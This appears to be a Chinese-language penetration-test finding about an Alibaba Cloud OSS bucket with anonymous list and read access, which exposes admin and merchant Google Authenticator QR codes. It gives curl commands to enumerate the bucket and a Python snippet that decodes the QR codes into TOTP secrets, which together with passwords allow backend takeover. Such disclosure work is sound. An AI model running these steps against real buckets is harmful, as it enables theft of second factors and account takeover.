# 阿里云 OSS 桶匿名 ListBucket/GetObject → 管理员与商户 Google Authenticator 绑定二维码成批泄露

## 结论

`<BUCKET>.oss-<REGION>.aliyuncs.com` 未配置私有 ACL/鉴权，匿名可 ListBucket 与 GetObject。桶内 `NB-PAY/admin/GooglePin/<userId>.jpg`、`NB-PAY/merchant/GooglePin/<userId>.jpg`（其他部署也见 `website/google-pin/<user>.jpeg`）是后台账号绑定 Google Authenticator 时展示的二维码 PNG；解码即得 `otpauth://totp/<issuer>?secret=<BASE32>`。配合口令（可爆破/已泄露）即可完成 2FA 登录——第二因子成批泄露。

## 前置

- 公网 HTTPS 可直连 OSS 原生端点；零凭据、零签名。
- 本机有 TUN/fake-IP/全局代理时必须 `curl --noproxy '*'`（requests 用 `trust_env=False`），否则拿到代理拦截页会误判桶不存在——本类探测最大假阳性来源。
- 全程只读 GET，不 PUT/DELETE/ACL。

## 步骤

### 1) 匿名列桶

```bash
curl -sS --noproxy '*' 'https://<BUCKET>.oss-<REGION>.aliyuncs.com/?list-type=2&max-keys=1000'
```

判据：`200` + `application/xml` + `<ListBucketResult>` 内含 `<Key>`；`<IsTruncated>true` 时用 `continuation-token` 翻页（实测 877 对象）。

### 2) 按前缀枚举 2FA 二维码

```bash
curl -sS --noproxy '*' 'https://<BUCKET>.oss-<REGION>.aliyuncs.com/?list-type=2&prefix=NB-PAY/admin/GooglePin/&max-keys=100'
curl -sS --noproxy '*' 'https://<BUCKET>.oss-<REGION>.aliyuncs.com/?list-type=2&prefix=NB-PAY/merchant/GooglePin/&max-keys=100'
```

实测分别 22 / 56 个 Key，形如 `NB-PAY/admin/GooglePin/<userId>.jpg`。

### 3) 下载并解码

```bash
curl -sS --noproxy '*' -o pin.jpg 'https://<BUCKET>.oss-<REGION>.aliyuncs.com/NB-PAY/admin/GooglePin/<userId>.jpg'
python3 - <<'PY'
import cv2
img = cv2.imread('pin.jpg')
print(cv2.QRCodeDetector().detectAndDecode(img)[0])
PY
```

判据：`200 image/jpeg`（实测 9277B，文件头 `89504e47` 即 PNG）；解码结果形如
`otpauth://totp/<issuer>?secret=<BASE32 种子>`。

### 4) 与业务侧交叉验证（排除测试残留）

登录同一运营方管理后台（如 `/xxx-admin/api/user/v1/list`），检查 `records[].quickBarcodeUrl`
是否指向同一 bucket/路径。若是，则证明该桶就是 2FA 二维码的正式存储位置。

## 判据

- ListBucket `200` 且 Key 清单非空 ⇒ 匿名列桶成立。
- `prefix=.../GooglePin/` 下对象可匿名下载且为可解码二维码 ⇒ TOTP 种子泄露成立。
- 两者叠加 + 后台 `quickBarcodeUrl` 指向同路径 ⇒ 生产环境真实暴露，非测试残留。

## 影响

- 管理员/商户第二因子可离线复算，配合口令即可接管后台。
- 同桶常混放 KYC 证件、聊天附件、站点配置等，需逐前缀盘点（本类目标实测 `/user/kyc/`、`website/` 等前缀）。
- 若桶内出现 `anon-put-proof.txt`、他人 `probe*` 对象，提示历史上可能匿名可写；可另行按无损方式验证 PUT→GET→DELETE（写操作需单独授权）。

## 失败原因

| 现象 | 原因/对策 |
|---|---|
| `403 AccessDenied` | 桶私有；改用随机 key：`404 NoSuchKey` 说明对象级匿名可读仍成立 |
| `404 NoSuchBucket` | 桶名或 region 写错 |
| `200` 但 body 是 HTML | 代理/CF 挑战页 → 加 `--noproxy '*'` 重试 |
| 二维码解不出 | 该图是头像/缩略图，不是 GooglePin 二维码；核对前缀与 content-type |
| 列桶被拒但对象可读 | 只给了对象级 public-read；按已知/推断的 key 直接 HEAD 判定 |